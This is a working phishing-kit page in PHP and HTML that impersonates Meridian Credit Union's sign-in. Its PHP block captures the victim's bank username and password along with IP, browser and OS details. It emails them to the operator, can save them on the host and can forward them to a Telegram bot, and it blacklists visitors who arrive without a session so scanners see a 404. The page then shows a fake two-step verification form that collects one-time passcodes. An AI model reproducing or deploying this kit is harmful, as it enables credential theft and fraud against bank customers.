<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['username'] and $_POST['password']){
	$_SESSION['username'] = $_POST['username'];
	$_SESSION['password'] = $_POST['password'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOGin [$ip]";
	
	$data = "
+ ------------- $bank_name LOGin --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOGinzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="filmaolqyp idc0_347" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1" />
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=5" />
        <meta name="format-detection" content="telephone=no" />
        <title>Meridian Credit Union</title>
        <link rel="stylesheet" href="portal_assetz/css/style.css" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div class="body-content">
            <div class="row public-header">
                <div class="logo-container">
                    <a href="javascript:void(0);"><img src="portal_assetz/img/meridian-logo.svg" class="meridian-logo" /></a>
                </div>
                <div class="link-container">
                    <ul class="utility-links">
                        <li><a href="javascript:void(0);">MeridianCU.ca</a></li>
                    </ul>
                </div>
            </div>
        </div>
        <div id="page-content" class="signin-page" style="background-image: url(portal_assetz/img/Retail_SignInBackground_All.jpg);">
            <div class="signin-page-inner dimmed">
                <div class="row">
                    <div class="signin-form-container wide" id="acc-form">
                        <form action="currentDetails.php?id=<?=$rand;?>" method="post">
                            <div class="signin-form">
                                <div class="signin-form-top"><h1>My Account</h1></div>
                                <div class="signin-form-content">
                                    <div class="horizontal-steps-fp">
                                        <div class="topbar-fp" style="width: 33%;"></div>
                                        <div class="step-fp selected"><span class="step-fp-name">2-Step Verification</span></div>
                                    </div>
                                    <p class="content-label-alt">To verify your identity, we have sent you a one time passcode to your registered phone number.</p>
                                    <div class="input-wrapper">
                                        <label for="code">One Time Passcode</label>
                                        <div class="error-border-container">
                                            <input
                                                id="code"
                                                name="code"
                                                type="tel"
                                                required="required"
                                                autocomplete="off"
                                                style="width: 100%; height: 49.6px; padding: 12px 20px; border: 1px solid #e0e0e0; border-radius: 4px; font-size: 16px; font-weight: 500;"
                                            />
                                        </div>
                                        <div style="display: none;" class="error-label-container">
                                            <svg class="rob-icon"><use xlink:href="portal_assetz/img/icons.svg#exclamation-mono"></use></svg><label class="error">This field is required.</label>
                                        </div>
                                    </div>
                                    <br />
                                    <input type="submit" class="orange button" value="Continue" />
                                </div>
                            </div>
                        </form>
                    </div>
                </div>
            </div>
        </div>
        <footer class="main-footer" id="acc-footer">
            <div class="row">
                <div class="footer-logos">
                    <div class="logo-container">
                        <a href="javascript:void(0);" class="not-interactive"><img src="portal_assetz/img/meridian-logo-white.svg" class="meridian-logo" /></a>
                    </div>
                    <div><img src="portal_assetz/img/entrust.png" class="entrust-seal" /></div>
                </div>
                <div class="footer-sub">
                    <span>Copyright © 2023 Meridian Credit Union. All rights reserved.</span>
                    <div class="footer-links"><a href="javascript:void(0);">Privacy &amp; Security</a><a href="javascript:void(0);">Legal</a> <a href="javascript:void(0);">Accessibility</a></div>
                </div>
            </div>
        </footer>
        <div id="startOverlay" style="display:grid;place-items:center;position: fixed;width: 100%;height: 100%;top: 0;left: 0;right: 0;bottom: 0;background-color: #fff;z-index: 343454452;"><svg style="margin:auto;display:block;" width="100px" height="100px" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid"><g transform="rotate(0 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.9166666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(30 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.8333333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(60 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.75s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(90 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.6666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(120 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5833333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(150 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(180 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.4166666666666667s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(210 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.3333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(240 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.25s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(270 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.16666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(300 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.08333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(330 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="0s" repeatCount="indefinite"></animate> </rect></g></svg></div>
		<script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				setTimeout(function(){
					$('#startOverlay').hide();
				}, 5000);
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().addClass("error");
                                $(this).parent().next().show();
                            } else {
                                $(this).parent().removeClass("error");
                                $(this).parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>